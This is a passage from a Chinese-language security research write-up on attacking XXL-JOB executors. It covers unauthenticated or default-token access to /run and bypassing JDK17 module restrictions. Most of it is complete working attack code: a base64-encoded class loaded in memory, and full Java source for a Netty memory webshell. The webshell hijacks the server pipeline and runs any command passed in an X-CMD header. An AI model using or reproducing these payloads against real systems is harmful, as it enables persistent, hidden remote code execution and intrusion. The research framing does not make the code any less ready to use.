UxqYXZhL2xhbmcvcmVmbGVjdC9NZXRob2Q7DADMAM0KAE4AzgEAGGphdmEvbGFuZy9yZWZsZWN0L01ldGhvZAcA0AEADXNldEFjY2Vzc2libGUBAAQoWilWDADSANMKANEA1AEAB3ZhbHVlT2YBABYoSSlMamF2YS9sYW5nL0ludGVnZXI7DADWANcKAMgA2AEABmludm9rZQEAOShMamF2YS9sYW5nL09iamVjdDtbTGphdmEvbGFuZy9PYmplY3Q7KUxqYXZhL2xhbmcvT2JqZWN0OwwA2gDbCgDRANwBABBqYXZhL2xhbmcvVGhyZWFkBwDeAQARZ2V0QWxsU3RhY2tUcmFjZXMBABEoKUxqYXZhL3V0aWwvTWFwOwwA4ADhCgDfAOIBAA1qYXZhL3V0aWwvTWFwBwDkAQAGa2V5U2V0AQARKClMamF2YS91dGlsL1NldDsMAOYA5wsA5QDoAQANamF2YS91dGlsL1NldAcA6gEACGl0ZXJhdG9yAQAWKClMamF2YS91dGlsL0l0ZXJhdG9yOwwA7ADtCwDrAO4BABJqYXZhL3V0aWwvSXRlcmF0b3IHAPABAAdoYXNOZXh0AQADKClaDADyAPMLAPEA9AEABG5leHQMAPYAUAsA8QD3AQAHZ2V0TmFtZQwA+QAYCgDfAPoBABFuaW9FdmVudExvb3BHcm91cAgA/AEAEGphdmEvbGFuZy9TdHJpbmcHAP4BAAhjb250YWlucwEAGyhMamF2YS9sYW5nL0NoYXJTZXF1ZW5jZTspWgwBAAEBCgD/AQIBAAZ0YXJnZXQIAQQBAA1nZXRGaWVsZFZhbHVlAQA4KExqYXZhL2xhbmcvT2JqZWN0O0xqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL09iamVjdDsMAQYBBwoAAgEIAQAIcnVubmFibGUIAQoBABF2YWwkZXZlbnRFeGVjdXRvcggBDAoATgD6AQAMTmlvRXZlbnRMb29wCAEPAQAIZW5kc1dpdGgBABUoTGphdmEvbGFuZy9TdHJpbmc7KVoMAREBEgoA/wETAQARdW53cmFwcGVkU2VsZWN0b3IIARUBAARrZXlzCAEXAQARamF2YS91dGlsL0hhc2hTZXQHARkBAAdpc0VtcHR5DAEbAPMKARoBHAEAB3RvQXJyYXkBABUoKVtMamF2YS9sYW5nL09iamVjdDsMAR4BHwoBGgEgAQAKYXR0YWNobWVudAgBIggAVwEABGhlYWQIASUIAPYBAAdoYW5kbGVyCAEoDACkAKUKAAIBKgEADGNoaWxkSGFuZGxlcggBLAEADXNldEZpZWxkVmFsdWUBADkoTGphdmEvbGFuZy9PYmplY3Q7TGphdmEvbGFuZy9TdHJpbmc7TGphdmEvbGFuZy9PYmplY3Q7KVYMAS4BLwoAAgEwAQAQamF2YS51dGlsLkJhc2U2NAgBMgEAB2Zvck5hbWUMATQAtgoATgE1AQAKZ2V0RGVjb2RlcggBNwEACWdldE1ldGhvZAwBOQDNCgBOAToBAAZkZWNvZGUIATwBABZzdW4ubWlzYy5CQVNFNjREZWNvZGVyCAE+AQAMZGVjb2RlQnVmZmVyCAFAAQAdamF2YS9pby9CeXRlQXJyYXlPdXRwdXRTdHJlYW0HAUIKAUMAJAEAHWphdmEvdXRpbC96aXAvR1pJUElucHV0U3RyZWFtBwFFAQAcamF2YS9pby9CeXRlQXJyYXlJbnB1dFN0cmVhbQcBRwEABShbQilWDAAgAUkKAUgBSgEAGChMamF2YS9pby9JbnB1dFN0cmVhbTspVgwAIAFMCgFGAU0BAARyZWFkAQAFKFtCKUkMAU8BUAoBRgFRAQAFd3JpdGUBAAcoW0JJSSlWDAFTAVQKAUMBVQEABWNsb3NlDAFXACEKAUYBWAoBQwFYAQALdG9CeXRlQXJyYXkBAAQoKVtCDAFbAVwKAUMBXQEACGdldEZpZWxkAQA+KExqYXZhL2xhbmcvQ2xhc3M7TGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvcmVmbGVjdC9GaWVsZDsBAEEoTGphdmEvbGFuZy9DbGFzczwqPjtMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9yZWZsZWN0L0ZpZWxkOwEAHmphdmEvbGFuZy9Ob1N1Y2hGaWVsZEV4Y2VwdGlvbgcBYgEAEGdldERlY2xhcmVkRmllbGQBAC0oTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvcmVmbGVjdC9GaWVsZDsMAWQBZQoATgFmAQAXamF2YS9sYW5nL3JlZmxlY3QvRmllbGQHAWgKAWkA1AEADWdldFN1cGVyY2xhc3MMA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";
        String className = "org.apache.http.web.handlers.jxXZQ.CheckerNettyHandler";
        try {
            Class.forName(className);
        } catch (ClassNotFoundException e) {
            try {
                new Definder().defineClass(Base64.getDecoder().decode(base64Str)).newInstance();
            } catch (Throwable ee) {
                ee.printStackTrace();
            }
        }
	}

  	public static class Definder extends ClassLoader {
        public Definder() {
            super(Thread.currentThread().getContextClassLoader());
        }

        public Class<?> defineClass(byte[] bytes) {
            return defineClass(null, bytes, 0, bytes.length);
        }
    }

}
```

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223100425-7p8852a.png)

‍

##### 执行器 /run 未授权注入Netty内存马 & Code Audit

漏洞产生逻辑在`com.xxl.job.core.server.EmbedServer`中

在执行器`Executor`端启动一个`Netty HTTP`服务端，供调度中心远程调用执行器执行任务，漏洞代码逻辑如下图

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223102945-by127jn.png)

若配置文件中未配置`accessToken`，会导致`acessToken == null`，从而无需`accessToken`即可未授权访问下面所有接口，包括`/run, /idleBeat, /kill`等等

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223101632-d4hn8pj.png)

‍

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223103449-tkwn2y3.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223103603-31fg50u.png)

### Challenge 04

#### 执行器内存马注入

自`xxl-job 2.3.1`开始，修复了之前默认`accessToken`为空的问题，并引入了默认`token`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223111208-2bydwek.png)

这里配置文件默认`accessToken = default_token`，加一个请求头`XXL-JOB-ACCESS-TOKEN: default_token`即可

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223110449-hnbkd6t.png)

‍

##### 正常命令执行回显到日志

```java
"glueSource": "import com.xxl.job.core.handler.IJobHandler;\nimport com.xxl.job.core.context.XxlJobHelper;\n\npublic class DemoGlueJobHandler extends IJobHandler {\n\n    @Override\n    public void execute() throws Exception {\n        StringBuilder out = new StringBuilder();\n        \n        Process process = Runtime.getRuntime().exec(new String[]{\"java\", \"-version\"});\n        \n        java.io.BufferedReader errorReader = new java.io.BufferedReader(\n            new java.io.InputStreamReader(process.getErrorStream())\n        );\n        \n        String line;\n        while ((line = errorReader.readLine()) != null) {\n            out.append(\"**********\").append(line).append(\"**********\\n\");\n        }\n        errorReader.close();\n        \n        int exitCode = process.waitFor();\n        if (exitCode != 0) {\n            java.io.BufferedReader reader = new java.io.BufferedReader(\n                new java.io.InputStreamReader(process.getInputStream())\n            );\n            while ((line = reader.readLine()) != null) {\n                out.append(\"[STDOUT] \").append(line).append(\"\\n\");\n            }\n            reader.close();\n        }\n\n        XxlJobHelper.log(out.toString());\n    }\n}",
```

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224173631-o3xaavp.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224173702-8eoqsjb.png)

‍

使用的`JDK`版本为`17.0.2`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224174108-ny4hoz7.png)

‍

##### JDK17模块化绕过探索

为高版本`XXL-JOB`，内存马逻辑中使用了非常多的反射，需要绕模块化机制，正常来说只需要`patchModule`一下将恶意类的`module`改为`java.base`就可以绕过了

故魔改内存马加上`patchModule`的逻辑

```java
package com.xxl.job.service.handler;

import io.netty.buffer.Unpooled;
import io.netty.channel.*;
import io.netty.channel.socket.SocketChannel;
import io.netty.handler.codec.http.*;
import io.netty.handler.timeout.IdleStateHandler;
import io.netty.util.CharsetUtil;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Field;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.concurrent.TimeUnit;

import com.xxl.job.core.context.XxlJobHelper;
import com.xxl.job.core.handler.IJobHandler;
import sun.misc.Unsafe;

public class DemoGlueJobHandler extends IJobHandler {

    @Override
    public void execute() throws Exception {

		// patchModule,绕JDK17
        Unsafe unsafe = getUnsafe();
        Module ObjectModule=Object.class.getModule();
        long address = unsafe.objectFieldOffset(Class.class.getDeclaredField("module"));
        unsafe.getAndSetObject(DemoGlueJobHandler.class, address, ObjectModule);

        try{
            ThreadGroup group = Thread.currentThread().getThreadGroup();
            Field threads = group.getClass().getDeclaredField("threads");
            threads.setAccessible(true);
            Thread[] allThreads = (Thread[]) threads.get(group);
            for (Thread thread : allThreads) {
                if (thread != null && thread.getName().contains("nioEventLoopGroup")) {
                    try {
                        Object target;
                        target = getFieldValue(getFieldValue(getFieldValue(thread, "target"), "runnable"), "val\$eventExecutor");
                        // NioEventLoop
                        if (target.getClass().getName().endsWith("NioEventLoop")) {
                            XxlJobHelper.log("NioEventLoop find");
                            HashSet set = (HashSet) getFieldValue(getFieldValue(target, "unwrappedSelector"), "keys");
                            if (!set.isEmpty()) {
                                Object keys = set.toArray()[0];

                                // pipeline
                                Object pipeline = getFieldValue(getFieldValue(keys, "attachment"), "pipeline");

                                // 替换 handler
                                Object aggregator = getFieldValue(getFieldValue(getFieldValue(pipeline, "head"), "next"), "handler");

                                // 设置初始化
                                setFieldValue(aggregator, "childHandler", new ChannelInitializer<SocketChannel>() {
                                    @Override
                                    public void initChannel(SocketChannel channel) throws Exception {
                                        channel.pipeline()
                                                .addLast(new IdleStateHandler(0, 0, 30 * 3, TimeUnit.SECONDS))  // beat 3N, close if idle
                                                .addLast(new HttpServerCodec())
                                                .addLast(new HttpObjectAggregator(5 * 1024 * 1024))  // merge request & reponse to FULL
                                                .addLast(new NettyThreadHandler());
                                    }
                                });
                                XxlJobHelper.log("ok?");
                                break;
                            }
                        }
                    } catch (Exception ignored) {
                        XxlJobHelper.log(ignored.toString());
                    }
                }
            }
        }catch (Exception e){
            XxlJobHelper.log(e.toString());
        }
    }

    public static Unsafe getUnsafe() throws Exception{
        //获得一个unsafe实例对象
        Field field = Unsafe.class.getDeclaredField("theUnsafe");
        field.setAccessible(true);
        Unsafe unsafe = (Unsafe) field.get(null);
        return unsafe;
    }

    @ChannelHandler.Sharable
    public class NettyThreadHandler extends ChannelDuplexHandler{
        @Override
        public void channelRead(ChannelHandlerContext ctx, Object msg) throws Exception {
            HttpRequest httpRequest = (HttpRequest)msg;
            if(httpRequest.headers().contains("X-CMD")) {
                String cmd = httpRequest.headers().get("X-CMD");
                String execResult = "";
                ArrayList<String> cmdList = new ArrayList<>();
                String osTyp = System.getProperty("os.name");
                if (osTyp != null && osTyp.toLowerCase().contains("win")) {
                    cmdList.add("cmd.exe");
                    cmdList.add("/c");
                } else {
                    cmdList.add("/bin/bash");
                    cmdList.add("-c");
                }
                cmdList.add(cmd);
                String[] cmds = cmdList.toArray(new String[0]);

                Process process = new ProcessBuilder(cmds).start();
                InputStream inputStream = process.getInputStream();
                BufferedReader reader = new BufferedReader(new InputStreamReader(inputStream, "UTF-8"));
                String line;
                while ((line = reader.readLine()) != null) {
                    execResult =execResult+line;
                }
                process.destroy();
                // 返回执行结果
                send(ctx, execResult, HttpResponseStatus.OK);
            }else {
                ctx.fireChannelRead(msg);
            }
        }
        private void send(ChannelHandlerContext ctx, String context, HttpResponseStatus status) {
            FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, status, Unpooled.copiedBuffer(context, CharsetUtil.UTF_8));
            response.headers().set(HttpHeaderNames.CONTENT_TYPE, "text/plain; charset=UTF-8");
            ctx.writeAndFlush(response).addListener(ChannelFutureListener.CLOSE);
        }
    }

    public Field getField(final Class<?> clazz, final String fieldName) {
        Field field = null;
        try {
            field = clazz.getDeclaredField(fieldName);
            field.setAccessible(true);
        } catch (NoSuchFieldException ex) {
            if (clazz.getSuperclass() != null){
                field = getField(clazz.getSuperclass(), fieldName);
            }
        }
        return field;
    }

    public Object getFieldValue(final Object obj, final String fieldName) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        return field.get(obj);
    }

    public void setFieldValue(final Object obj, final String fieldName, final Object value) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        field.set(obj, value);
    }

}
```

但是依然抛出异常

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224174922-zefg8mw.png)

在`java.lang.reflect.AccessibleObject#checkCanSetAccessible(java.lang.Class<?>, java.lang.Class<?>, boolean)`方法打断点找原因

可以看到`caller`不是`DemoGlueJobHandler`而是`org.codehaus.groovy.vmplugin.v8.IndyInterface$$InjectedInvoker/0x00000098016f0c00`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224175402-7fyyftx.png)

‍

‍

‍

当直接添加虚拟机选项把模块化机制放开

```java
--add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/java.lang.invoke=ALL-UNNAMED --add-opens java.base/java.lang.reflect=ALL-UNNAMED --add-opens java.base/java.util=ALL-UNNAMED --add-opens java.base/java.util.concurrent=ALL-UNNAMED --add-opens java.base/java.util.stream=ALL-UNNAMED --add-opens java.base/java.io=ALL-UNNAMED --add-opens java.base/java.nio=ALL-UNNAMED --add-opens java.base/java.nio.channels=ALL-UNNAMED --add-opens java.base/java.nio.file=ALL-UNNAMED --add-opens java.base/java.net=ALL-UNNAMED --add-opens java.base/java.security=ALL-UNNAMED --add-opens java.base/java.math=ALL-UNNAMED --add-opens java.base/java.text=ALL-UNNAMED --add-opens java.base/java.time=ALL-UNNAMED --add-opens java.base/java.util.jar=ALL-UNNAMED --add-opens java.base/java.util.zip=ALL-UNNAMED --add-opens java.base/sun.nio.ch=ALL-UNNAMED --add-opens java.base/sun.security.util=ALL-UNNAMED --add-opens java.base/jdk.internal.misc=ALL-UNNAMED --add-opens java.base/jdk.internal.loader=ALL-UNNAMED --add-opens java.base/jdk.internal.ref=ALL-UNNAMED --add-opens java.base/jdk.internal.vm=ALL-UNNAMED
```

就可以正常注入内存马了

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224162909-8jwaazy.png)

‍

‍

‍

### XXL-JOB & Netty 内存马

#### 执行器初始化流程分析

以`XXL-JOB 2.3.1`为例

执行器初始化流程如图所示，最终调用至`EmbedServer#start`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251223133443-maxzupv.png)

在`EmbedServer#start`方法中，调用`bootstrap.bind(port)`绑定端口

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224095352-cwv4k6m.png)

调用至`io.netty.bootstrap.ServerBootstrap#init`进行初始化

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224095609-4o1139x.png)

在`pipeline`中加入`ServerBootstrapAcceptor`​

当我们在调度后台点击”执行任务”的时候

​`ServerBootstrapAcceptor`的作用是接收`accept`到的新连接，然后调用`ServerBootstrapAcceptor#channelRead`方法

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224102203-8w5b65d.png)

​`ServerBootstrapAcceptor#channelRead`方法中会添加`childHandler`，并注册`EventLoopGroup`中

添加`childHandler`的操作就会走到`EmbedServer#start`方法中重写的`initChannel`方法

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224103111-8hqko1t.png)

其中`EmbedHttpServerHandler`是负责处理`/run`等路由的逻辑的

调用至`com.xxl.job.core.server.EmbedServer.EmbedHttpServerHandler#channelRead0`​

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224103649-apqna22.png)

处理请求的逻辑在`com.xxl.job.core.server.EmbedServer.EmbedHttpServerHandler#process`方法中，跟进，是很熟悉的处理逻辑了

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224103824-6xaqjni.png)

‍

获取当前线程所属的线程组看细节，

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224105822-epo3nwi.png)

这里`DefaultChannelPipeline`就是`ServerBootstrap#init`中的`pipeline`，`Netty`中`pipeline`是由多个`handler`构成的双向列表，这里的`head`是虚拟头节点，它的`next`指向第一个真实的`handler`，即`ServerBootstrapAcceptor`，和我们之前分析的`ServerBootstrap#init`完美契合

‍

一种注入内存马的思路是直接改`childHandler`，添加一个恶意的`handler`来处理`HTTP`请求

只需要一步一步把`handler`提取出来，然后给`childhandler`重新赋值即可

文章 `https://www.kitsch.life/2024/01/31/xxl-job%e5%88%a9%e7%94%a8%e7%a0%94%e7%a9%b6/` 给出了低版本`xxl-job`的`netty`内存马代码，但是还是老问题，从`xxl-job 2.3.0`开始，`execute()`方法改为无参，`XxlJobLogger.log`修改为`XxlJobHelper.log`​

修改后代码如下所示

```java
import io.netty.buffer.Unpooled;
import io.netty.channel.*;
import io.netty.channel.socket.SocketChannel;
import io.netty.handler.codec.http.*;
import io.netty.handler.timeout.IdleStateHandler;
import io.netty.util.CharsetUtil;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Field;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.concurrent.TimeUnit;

import com.xxl.job.core.context.XxlJobHelper;
import com.xxl.job.core.handler.IJobHandler;

public class DemoGlueJobHandler extends IJobHandler {

	@Override
	public void execute() throws Exception {
		XxlJobHelper.log("XXL-JOB, Hello World.");
        try{
            ThreadGroup group = Thread.currentThread().getThreadGroup();
            Field threads = group.getClass().getDeclaredField("threads");
            threads.setAccessible(true);
            Thread[] allThreads = (Thread[]) threads.get(group);
            for (Thread thread : allThreads) {
                if (thread != null && thread.getName().contains("nioEventLoopGroup")) {
                    try {
                        Object target;

                        try {
                            target = getFieldValue(getFieldValue(getFieldValue(thread, "target"), "runnable"), "val\$eventExecutor");
                        } catch (Exception e) {
                            continue;
                        }

                        // NioEventLoop
                        if (target.getClass().getName().endsWith("NioEventLoop")) {
                            XxlJobHelper.log("NioEventLoop find");
                            HashSet set = (HashSet) getFieldValue(getFieldValue(target, "unwrappedSelector"), "keys");
                            if (!set.isEmpty()) {
                                Object keys = set.toArray()[0];

                                // pipeline
                                Object pipeline = getFieldValue(getFieldValue(keys, "attachment"), "pipeline");

                                // 替换 handler
                                Object aggregator = getFieldValue(getFieldValue(getFieldValue(pipeline, "head"), "next"), "handler");

                                // 设置初始化
                                setFieldValue(aggregator, "childHandler", new ChannelInitializer<SocketChannel>() {
                                    @Override
                                    public void initChannel(SocketChannel channel) throws Exception {
                                        channel.pipeline()
                                                .addLast(new IdleStateHandler(0, 0, 30 * 3, TimeUnit.SECONDS))  // beat 3N, close if idle
                                                .addLast(new HttpServerCodec())
                                                .addLast(new HttpObjectAggregator(5 * 1024 * 1024))  // merge request & reponse to FULL
                                                .addLast(new NettyThreadHandler());
                                    }
                                });
                                XxlJobHelper.log("ok?");
                                break;
                            }
                        }
                    } catch (Exception ignored) {
                        XxlJobHelper.log(ignored.toString());
                    }
                }
            }
        }catch (Exception e){
            XxlJobHelper.log(e.toString());
        }
	}

  	@ChannelHandler.Sharable
    public class NettyThreadHandler extends ChannelDuplexHandler{
        @Override
        public void channelRead(ChannelHandlerContext ctx, Object msg) throws Exception {
            HttpRequest httpRequest = (HttpRequest)msg;
            if(httpRequest.headers().contains("X-CMD")) {
                String cmd = httpRequest.headers().get("X-CMD");
                String execResult = "";
                ArrayList<String> cmdList = new ArrayList<>();
                String osTyp = System.getProperty("os.name");
                if (osTyp != null && osTyp.toLowerCase().contains("win")) {
                    cmdList.add("cmd.exe");
                    cmdList.add("/c");
                } else {
                    cmdList.add("/bin/bash");
                    cmdList.add("-c");
                }
                cmdList.add(cmd);
                String[] cmds = cmdList.toArray(new String[0]);

                Process process = new ProcessBuilder(cmds).start();
                InputStream inputStream = process.getInputStream();
                BufferedReader reader = new BufferedReader(new InputStreamReader(inputStream, "UTF-8"));
                String line;
                while ((line = reader.readLine()) != null) {
                    execResult =execResult+line;
                }
                process.destroy();
                // 返回执行结果
                send(ctx, execResult, HttpResponseStatus.OK);
            }else {
                ctx.fireChannelRead(msg);
            }
        }
        private void send(ChannelHandlerContext ctx, String context, HttpResponseStatus status) {
            FullHttpResponse response = new DefaultFullHttpResponse(HttpVersion.HTTP_1_1, status, Unpooled.copiedBuffer(context, CharsetUtil.UTF_8));
            response.headers().set(HttpHeaderNames.CONTENT_TYPE, "text/plain; charset=UTF-8");
            ctx.writeAndFlush(response).addListener(ChannelFutureListener.CLOSE);
        }
    }

  	public Field getField(final Class<?> clazz, final String fieldName) {
        Field field = null;
        try {
            field = clazz.getDeclaredField(fieldName);
            field.setAccessible(true);
        } catch (NoSuchFieldException ex) {
            if (clazz.getSuperclass() != null){
                field = getField(clazz.getSuperclass(), fieldName);
            }
        }
        return field;
    }

    public Object getFieldValue(final Object obj, final String fieldName) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        return field.get(obj);
    }

    public void setFieldValue(final Object obj, final String fieldName, final Object value) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        field.set(obj, value);
    }

}
```

​`execute()`方法为提取`handler`并为`childhandler`重新赋值的逻辑

​`NettyThreadHandler`为自定义恶意`handler`，让后续的`HTTP`请求走`NettyThreadHandler#channelRead`​

成功修改

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224130407-5nt5gg1.png)

![image](https://img-1325537595.cos.ap-beijing.myqcloud.com/assets/image-20251224130452-g2q2e3c.png)

‍

---

‍

参考文章

<http://www.bmth666.cn/2024/07/09/XXL-JOB-Executor-%E5%86%85%E5%AD%98%E9%A9%AC%E6%B3%A8%E5%85%A5/index.html>

<https://www.kitsch.life/2024/01/31/xxl-job%e5%88%a9%e7%94%a8%e7%a0%94%e7%a9%b6/>

<https://mp.weixin.qq.com/s/aFE5BXTpnLaCymUJFAC3og>

<https://mp.weixin.qq.com/s/CxKbdkZqKftf1cP0BvBeUQ>

<https://github.com/RuoJi6/xxl-job-FLM>
